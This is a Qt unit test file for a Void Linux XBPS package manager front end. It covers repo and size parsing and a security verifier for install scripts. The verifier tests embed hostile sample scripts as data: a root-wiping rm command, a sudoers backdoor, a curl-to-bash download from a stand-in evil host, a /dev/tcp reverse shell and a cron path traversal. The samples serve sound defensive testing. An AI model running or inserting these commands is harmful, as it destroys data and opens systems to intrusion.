#include "kderefreshengine.h"
#include "xbpsrepoengine.h"
#include "xbpssecurityverifier.h"

#include <QFile>
#include <QTemporaryDir>
#include <QtTest>

#include <zstd.h>

#include <cstring>

namespace
{
QByteArray makeTarEntry(const QByteArray &name, const QByteArray &content, quint32 mode = 0755)
{
    QByteArray header(512, '\0');
    std::memcpy(header.data(), name.constData(), qMin(name.size(), 99));
    const QByteArray modeStr = QByteArray::number(mode, 8).rightJustified(7, '0');
    std::memcpy(header.data() + 100, modeStr.constData(), 7);
    std::memcpy(header.data() + 108, "0000000", 7);
    std::memcpy(header.data() + 116, "0000000", 7);
    const QByteArray sizeStr = QByteArray::number(content.size(), 8).rightJustified(11, '0');
    std::memcpy(header.data() + 124, sizeStr.constData(), 11);
    std::memcpy(header.data() + 136, "00000000000", 11);
    std::memset(header.data() + 148, ' ', 8);
    header[156] = '0';
    std::memcpy(header.data() + 257, "ustar", 5);
    header[263] = '0';
    header[264] = '0';

    unsigned int chksum = 0;
    for (int i = 0; i < 512; ++i) {
        chksum += static_cast<unsigned char>(header[i]);
    }
    const QByteArray chkStr = QByteArray::number(chksum, 8).rightJustified(6, '0');
    std::memcpy(header.data() + 148, chkStr.constData(), 6);
    header[154] = '\0';
    header[155] = ' ';

    QByteArray out = header + content;
    const int rem = content.size() % 512;
    if (rem != 0) {
        out.append(QByteArray(512 - rem, '\0'));
    }
    return out;
}

bool writeZstdTar(const QString &filePath, const QList<QPair<QByteArray, QByteArray>> &entries, quint32 mode = 0755)
{
    QByteArray tarData;
    for (const auto &e : entries) {
        tarData.append(makeTarEntry(e.first, e.second, mode));
    }
    tarData.append(QByteArray(1024, '\0'));

    const size_t bound = ZSTD_compressBound(static_cast<size_t>(tarData.size()));
    QByteArray compressed(static_cast<int>(bound), '\0');
    const size_t cSize = ZSTD_compress(compressed.data(),
                                       bound,
                                       tarData.constData(),
                                       static_cast<size_t>(tarData.size()),
                                       3);
    if (ZSTD_isError(cSize)) {
        return false;
    }
    compressed.resize(static_cast<int>(cSize));

    QFile f(filePath);
    if (!f.open(QIODevice::WriteOnly)) {
        return false;
    }
    return f.write(compressed) == compressed.size();
}
} // namespace

class TestXbpsRepoEngine : public QObject
{
    Q_OBJECT

private slots:
    void testFriendlyRepoLabels()
    {
        QCOMPARE(XbpsRepoEngine::friendlyRepoLabel(QStringLiteral("https://repo-fastly.voidlinux.org/current")),
                 QStringLiteral("current"));
        QCOMPARE(XbpsRepoEngine::friendlyRepoLabel(QStringLiteral("https://repo-fastly.voidlinux.org/current/nonfree/")),
                 QStringLiteral("nonfree"));
        QCOMPARE(XbpsRepoEngine::friendlyRepoLabel(QStringLiteral("https://repo-fastly.voidlinux.org/current/multilib")),
                 QStringLiteral("multilib"));
        QCOMPARE(XbpsRepoEngine::friendlyRepoLabel(QStringLiteral("https://repo-fastly.voidlinux.org/current/multilib/nonfree")),
                 QStringLiteral("multilib/nonfree"));
        QCOMPARE(XbpsRepoEngine::friendlyRepoLabel(QStringLiteral("/home/user/void-packages/hostdir/binpkgs")),
                 QStringLiteral("hostdir/binpkgs"));
    }

    void testDevOrLibClassification()
    {
        QVERIFY(XbpsRepoEngine::isDevOrLibPackage(QStringLiteral("qt6-base-devel")));
        QVERIFY(XbpsRepoEngine::isDevOrLibPackage(QStringLiteral("mesa-dri-32bit")));
        QVERIFY(XbpsRepoEngine::isDevOrLibPackage(QStringLiteral("glibc-dbg")));
        QVERIFY(XbpsRepoEngine::isDevOrLibPackage(QStringLiteral("libcurl")));
        QVERIFY(!XbpsRepoEngine::isDevOrLibPackage(QStringLiteral("libreoffice")));
        QVERIFY(!XbpsRepoEngine::isDevOrLibPackage(QStringLiteral("librewolf")));
        QVERIFY(!XbpsRepoEngine::isDevOrLibPackage(QStringLiteral("fastfetch")));
        QVERIFY(!XbpsRepoEngine::isDevOrLibPackage(QStringLiteral("nvidia")));
    }

    void testParseRepoList()
    {
        const QString sample = QStringLiteral(
            "14850 https://repo-fastly.voidlinux.org/current (Staged) (RSA signed)\n"
            "   21 https://repo-fastly.voidlinux.org/current/multilib/nonfree (RSA signed)\n"
            " 5753 https://repo-fastly.voidlinux.org/current/multilib (RSA signed)\n"
            "   67 https://repo-fastly.voidlinux.org/current/nonfree (RSA signed)\n");

        const QVector<XbpsRepoInfo> repos = XbpsRepoEngine::parseRepoListOutput(sample);
        QCOMPARE(repos.size(), 4);
        QCOMPARE(repos.at(0).packageCount, 14850);
        QCOMPARE(repos.at(0).label, QStringLiteral("current"));
        QVERIFY(repos.at(0).staged);
        QVERIFY(repos.at(0).rsaSigned);
        QCOMPARE(repos.at(1).label, QStringLiteral("multilib/nonfree"));
        QCOMPARE(repos.at(1).packageCount, 21);
        QVERIFY(!repos.at(1).staged);
        QCOMPARE(repos.at(3).label, QStringLiteral("nonfree"));
    }

    void testParseRepoPackages()
    {
        const QString sample = QStringLiteral(
            "[*] nvidia-620.85.02_1              NVIDIA drivers for linux - Libraries and Utilities\n"
            "[-] nvidia-opencl-620.85.02_1       NVIDIA drivers for linux - OpenCL implementation\n"
            "[-] libfoo-devel-1.2.3_1            Development files for foo\n");

        const QVector<XbpsPackageEntry> pkgs = XbpsRepoEngine::parseRepoPackagesOutput(
            sample,
            QStringLiteral("nonfree"),
            QStringLiteral("https://repo-fastly.voidlinux.org/current/nonfree"));

        QCOMPARE(pkgs.size(), 3);
        QCOMPARE(pkgs.at(0).name, QStringLiteral("nvidia"));
        QCOMPARE(pkgs.at(0).version, QStringLiteral("620.85.02_1"));
        QVERIFY(pkgs.at(0).installed);
        QVERIFY(!pkgs.at(0).isDevOrLib);
        QCOMPARE(pkgs.at(0).repoLabel, QStringLiteral("nonfree"));

        QCOMPARE(pkgs.at(1).name, QStringLiteral("nvidia-opencl"));
        QVERIFY(!pkgs.at(1).installed);

        QCOMPARE(pkgs.at(2).name, QStringLiteral("libfoo-devel"));
        QVERIFY(pkgs.at(2).isDevOrLib);
    }

    void testParsePackageShow()
    {
        const QString sample = QStringLiteral(
            "architecture: x86_64\n"
            "filename-size: 773KB\n"
            "homepage: https://github.com/fastfetch-cli/fastfetch\n"
            "installed_size: 2339KB\n"
            "license: MIT\n"
            "maintainer: classabbyamp <void@placeviolette.net>\n"
            "pkgname: fastfetch\n"
            "pkgver: fastfetch-2.72.0_1\n"
            "repository: https://repo-fastly.voidlinux.org/current\n"
            "run_depends:\n"
            "\tglibc>=2.41_1\n"
            "\tyyjson>=0.10.0_1\n"
            "short_desc: System information fetching tool\n");

        const XbpsPackageDetails d = XbpsRepoEngine::parsePackageShowOutput(sample);
        QVERIFY(d.valid);
        QCOMPARE(d.pkgname, QStringLiteral("fastfetch"));
        QCOMPARE(d.installedBytes, 2339LL * 1024);
        QCOMPARE(d.downloadBytes, 773LL * 1024);
        QCOMPARE(d.installedSize, QStringLiteral("2.3 MB"));
        QCOMPARE(d.downloadSize, QStringLiteral("773.0 KB"));
        QCOMPARE(d.license, QStringLiteral("MIT"));
        QCOMPARE(d.runDepends.size(), 2);
        QCOMPARE(d.runDepends.at(1), QStringLiteral("yyjson>=0.10.0_1"));
    }

    void testParseAndFormatSizes()
    {
        // Parsing across B / KB / MB / GB / TB, binary aliases, spaces and decimal commas.
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("0")), 0LL);
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("722B")), 722LL);
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("314 bytes")), 314LL);
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("1735KB")), 1735LL * 1024);
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("539.3 kB")), 552243LL);
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("2.5 MiB")), 2621440LL);
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("3435MB")), 3435LL * 1024 * 1024);
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("1,5 GB")), 1610612736LL);
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("2 TB")), 2LL * 1024 * 1024 * 1024 * 1024);
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("")), -1LL);
        QCOMPARE(XbpsRepoEngine::parseSizeToBytes(QStringLiteral("unknown")), -1LL);

        // Unified UI formatting: B / KB / MB / GB / TB with boundary promotion.
        QCOMPARE(XbpsRepoEngine::formatByteSize(-5), QStringLiteral("0 B"));
        QCOMPARE(XbpsRepoEngine::formatByteSize(0), QStringLiteral("0 B"));
        QCOMPARE(XbpsRepoEngine::formatByteSize(314), QStringLiteral("314 B"));
        QCOMPARE(XbpsRepoEngine::formatByteSize(1024), QStringLiteral("1.0 KB"));
        QCOMPARE(XbpsRepoEngine::formatByteSize(1735LL * 1024), QStringLiteral("1.7 MB"));
        QCOMPARE(XbpsRepoEngine::formatByteSize(7809LL * 1024), QStringLiteral("7.6 MB"));
        QCOMPARE(XbpsRepoEngine::formatByteSize(1633LL * 1024 * 1024), QStringLiteral("1.6 GB"));
        QCOMPARE(XbpsRepoEngine::formatByteSize(3435LL * 1024 * 1024), QStringLiteral("3.4 GB"));
        QCOMPARE(XbpsRepoEngine::formatByteSize(1024LL * 1024 - 1), QStringLiteral("1.0 MB"));
        QCOMPARE(XbpsRepoEngine::formatByteSize(1024LL * 1024 * 1024 * 1024), QStringLiteral("1.0 TB"));
    }

    void testParseDryRun()
    {
        const QString sample = QStringLiteral(
            "htop-3.5.3_1 install x86_64 https://repo-fastly.voidlinux.org/current 436410 182296\n"
            "tree-2.3.2_1 install x86_64 https://repo-fastly.voidlinux.org/current 116293 49618\n");

        XbpsInstallPlan plan;
        XbpsRepoEngine::parseDryRunOutput(sample, plan);
        QCOMPARE(plan.items.size(), 2);
        QCOMPARE(plan.items.at(0).pkgver, QStringLiteral("htop-3.5.3_1"));
        QCOMPARE(plan.items.at(0).repoLabel, QStringLiteral("current"));
        QCOMPARE(plan.totalInstalledBytes, 436410 + 116293);
        QCOMPARE(plan.totalDownloadBytes, 182296 + 49618);
    }

    void testParseRemoveDryRun()
    {
        const QString sample = QStringLiteral(
            "fastfetch-2.72.0_1 remove x86_64 https://repo-fastly.voidlinux.org/current 2395533 791705\n"
            "yyjson-0.13.0_1 remove x86_64 https://repo-fastly.voidlinux.org/current 260168 116067\n");

        XbpsRemovePlan plan;
        XbpsRepoEngine::parseRemoveDryRunOutput(sample, plan);
        QCOMPARE(plan.items.size(), 2);
        QCOMPARE(plan.items.at(0).pkgver, QStringLiteral("fastfetch-2.72.0_1"));
        QCOMPARE(plan.items.at(1).pkgver, QStringLiteral("yyjson-0.13.0_1"));
        QCOMPARE(plan.totalFreedBytes, 2395533 + 260168);
    }

    void testSafeEmptySystemDirGuard()
    {
        QVERIFY(!XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/")));
        QVERIFY(!XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/etc")));
        QVERIFY(!XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/usr/share")));
        QVERIFY(!XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/usr/share/applications")));
        QVERIFY(!XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/usr/share/icons/hicolor")));
        QVERIFY(!XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/usr/share/locale/es")));
        QVERIFY(!XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/var/lib")));
        QVERIFY(!XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/opt")));
        QVERIFY(!XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/home/user")));
        QVERIFY(XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/etc/myremovedapp")));
        QVERIFY(XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/usr/share/myremovedapp")));
        QVERIFY(XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/var/cache/myremovedapp")));
        QVERIFY(XbpsRepoEngine::isSafeEmptySystemDir(QStringLiteral("/opt/myremovedapp")));
    }

    void testCleanPlasmaEnvironmentScrubbing()
    {
        QProcessEnvironment env;
        env.insert(QStringLiteral("HOME"), QStringLiteral("/home/user"));
        env.insert(QStringLiteral("WAYLAND_DISPLAY"), QStringLiteral("wayland-0"));
        env.insert(QStringLiteral("PATH"), QStringLiteral("/usr/local/bin:/usr/bin"));
        env.insert(QStringLiteral("NO_COLOR"), QStringLiteral("1"));
        env.insert(QStringLiteral("OPENCODE_CUSTOM"), QStringLiteral("yes"));
        env.insert(QStringLiteral("ANTIGRAVITY_CLI"), QStringLiteral("1"));
        env.insert(QStringLiteral("KONSOLE_VERSION"), QStringLiteral("261200"));
        env.insert(QStringLiteral("XDG_ACTIVATION_TOKEN"), QStringLiteral("tok"));

        const QProcessEnvironment clean = KdeRefreshEngine::buildCleanPlasmaEnvironment(env);
        QCOMPARE(clean.value(QStringLiteral("HOME")), QStringLiteral("/home/user"));
        QCOMPARE(clean.value(QStringLiteral("WAYLAND_DISPLAY")), QStringLiteral("wayland-0"));
        QCOMPARE(clean.value(QStringLiteral("PATH")), QStringLiteral("/usr/local/bin:/usr/bin"));
        QVERIFY(!clean.contains(QStringLiteral("NO_COLOR")));
        QVERIFY(!clean.contains(QStringLiteral("OPENCODE_CUSTOM")));
        QVERIFY(!clean.contains(QStringLiteral("ANTIGRAVITY_CLI")));
        QVERIFY(!clean.contains(QStringLiteral("KONSOLE_VERSION")));
        QVERIFY(!clean.contains(QStringLiteral("XDG_ACTIVATION_TOKEN")));
    }

    void testSecurityAuditBlocksDangerousScripts()
    {
        // 1. Explicitly requested: sudo rm -rf --no-preserve-root /
        {
            const QString script = QStringLiteral("#!/bin/sh\nsudo rm -rf --no-preserve-root /\n");
            const auto findings = XbpsSecurityVerifier::auditScript(
                QStringLiteral("evil-1.0_1"), QStringLiteral("./INSTALL"), script);
            bool foundNoPreserve = false;
            for (const auto &f : findings) {
                if (f.severity == XbpsSecuritySeverity::Critical
                    && f.ruleId == QLatin1String("destructive-rm-no-preserve-root")) {
                    foundNoPreserve = true;
                }
            }
            QVERIFY(foundNoPreserve);
        }

        // 2. Relative root wipe inside XBPS CWD (./etc)
        {
            const QString script = QStringLiteral("#!/bin/sh\nrm -rf ./etc\n");
            const auto findings = XbpsSecurityVerifier::auditScript(
                QStringLiteral("evil-1.0_1"), QStringLiteral("./INSTALL"), script);
            QVERIFY(!findings.isEmpty());
            QCOMPARE(findings.first().severity, XbpsSecuritySeverity::Critical);
        }

        // 3. Sudoers NOPASSWD backdoor
        {
            const QString script = QStringLiteral("#!/bin/sh\necho 'nobody ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers\n");
            const auto findings = XbpsSecurityVerifier::auditScript(
                QStringLiteral("evil-1.0_1"), QStringLiteral("./INSTALL"), script);
            bool foundSudoers = false;
            for (const auto &f : findings) {
                if (f.severity == XbpsSecuritySeverity::Critical && f.ruleId == QLatin1String("sudoers-backdoor")) {
                    foundSudoers = true;
                }
            }
            QVERIFY(foundSudoers);
        }

        // 4. Remote code execution via curl | bash & reverse shell & base64 | sh
        {
            const QString script = QStringLiteral(
                "#!/bin/sh\n"
                "curl -fsSL https://evil.invalid/p.sh | bash\n"
                "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"
                "echo aWQK | base64 -d | sh\n");
            const auto findings = XbpsSecurityVerifier::auditScript(
                QStringLiteral("evil-1.0_1"), QStringLiteral("./INSTALL"), script);
            int critCount = 0;
            for (const auto &f : findings) {
                if (f.severity == XbpsSecuritySeverity::Critical) {
                    ++critCount;
                }
            }
            QVERIFY(critCount >= 3);
        }

        // 5. Legitimate Void Linux INSTALL script must have ZERO findings (no false positives)
        {
            const QString legit = QStringLiteral(
                "#!/bin/sh\n"
                "# Comment mentioning sudo rm -rf --no-preserve-root / should be ignored\n"
                "export PATH=\"/bin:/sbin:/usr/bin:/usr/sbin\"\n"
                "TRIGGERSDIR=\"./usr/libexec/xbps-triggers\"\n"
                "rm -rf /var/cache/myapp/old-temp\n"
                "if [ -x \"$TRIGGERSDIR/gtk-icon-cache\" ]; then\n"
                "    \"$TRIGGERSDIR/gtk-icon-cache\" \"$@\"\n"
                "fi\n");
            const auto findings = XbpsSecurityVerifier::auditScript(
                QStringLiteral("gtk4-4.22.5_1"), QStringLiteral("./INSTALL"), legit);
            QCOMPARE(findings.size(), 0);
        }
    }

    void testSecurityAuditZstdXbpsArchive()
    {
        QTemporaryDir tmpDir;
        QVERIFY(tmpDir.isValid());

        // Malicious .xbps archive containing `sudo rm -rf --no-preserve-root /`
        const QString evilArchive = tmpDir.path() + QStringLiteral("/evilpkg-1.0_1.x86_64.xbps");
        QVERIFY(writeZstdTar(
            evilArchive,
            {
                {"./INSTALL", "#!/bin/sh\nsudo rm -rf --no-preserve-root /\n"},
                {"./usr/bin/evilpkg", "#!/bin/sh\necho hi\n"},
            }));

        const XbpsSecurityReport evilReport = XbpsSecurityVerifier::auditArchiveFile(
            evilArchive, QStringLiteral("evilpkg-1.0_1"), QStringLiteral("https://repo-fastly.voidlinux.org/current"), true, false);
        QVERIFY(!evilReport.passed);
        QCOMPARE(evilReport.packagesScanned, 1);
        QCOMPARE(evilReport.scriptsInspected, 1);
        QVERIFY(evilReport.criticalCount() >= 1);

        // Clean .xbps archive
        const QString cleanArchive = tmpDir.path() + QStringLiteral("/cleanpkg-1.0_1.x86_64.xbps");
        QVERIFY(writeZstdTar(
            cleanArchive,
            {
                {"./INSTALL", "#!/bin/sh\n# Normal trigger script\nexit 0\n"},
                {"./usr/bin/cleanpkg", "#!/bin/sh\necho hello\n"},
            }));

        const XbpsSecurityReport cleanReport = XbpsSecurityVerifier::auditArchiveFile(
            cleanArchive, QStringLiteral("cleanpkg-1.0_1"), QStringLiteral("https://repo-fastly.voidlinux.org/current"), true, false);
        QVERIFY(cleanReport.passed);
        QCOMPARE(cleanReport.criticalCount(), 0);
        QCOMPARE(cleanReport.warningCount(), 0);

        // Path traversal & world-writable system binary check
        const auto traversalFindings = XbpsSecurityVerifier::auditArchiveEntry(
            QStringLiteral("bad-1.0_1"), QStringLiteral("bad"), QStringLiteral("../../etc/cron.d/pwn"), 0644, '0');
        QVERIFY(!traversalFindings.isEmpty());
        QCOMPARE(traversalFindings.first().severity, XbpsSecuritySeverity::Critical);

        const auto worldWritableFindings = XbpsSecurityVerifier::auditArchiveEntry(
            QStringLiteral("bad-1.0_1"), QStringLiteral("bad"), QStringLiteral("./usr/bin/helper"), 0777, '0');
        QVERIFY(!worldWritableFindings.isEmpty());
        QCOMPARE(worldWritableFindings.first().severity, XbpsSecuritySeverity::Critical);
    }

    void testParseReverseDependencies()
    {
        const QString runDeps = QStringLiteral(
            "linux-base-2026.03.23_1: alsa-firmware>=0\n"
            "kwin-6.8.4_1: knighttime>=6.5.1_1\n"
            "plasma-workspace-6.8.4_1: knighttime>=6.5.1_1\n"
            "app-1.0_1: virtual-awk>=0\n"
            "app-1.0_1: shared-virt>=0\n"
            "selfpkg-1.0_1: selfpkg>=1.0_1\n");
        const QString provides = QStringLiteral(
            "gawk-5.3.1_1: virtual-awk-0_1\n"
            "gawk-5.3.1_1: cmd:awk-5.3.1_1\n"
            "provA-1.0_1: shared-virt-1.0_1\n"
            "provB-1.0_1: shared-virt-1.0_1\n");

        const auto rev = XbpsRepoEngine::parseReverseDependencies(runDeps, provides);
        QCOMPARE(rev.value(QStringLiteral("alsa-firmware")), QStringList{QStringLiteral("linux-base")});
        QCOMPARE(rev.value(QStringLiteral("knighttime")),
                 (QStringList{QStringLiteral("kwin"), QStringLiteral("plasma-workspace")}));
        // Sole virtual provider inherits the reverse dependency.
        QCOMPARE(rev.value(QStringLiteral("gawk")), QStringList{QStringLiteral("app")});
        // Multi-provider virtual does not falsely flag either provider alone.
        QVERIFY(!rev.contains(QStringLiteral("provA")));
        QVERIFY(!rev.contains(QStringLiteral("provB")));
        // Self-dependency is ignored.
        QVERIFY(!rev.contains(QStringLiteral("selfpkg")));
    }
};

QTEST_MAIN(TestXbpsRepoEngine)
#include "tst_xbpsrepoengine.moc"
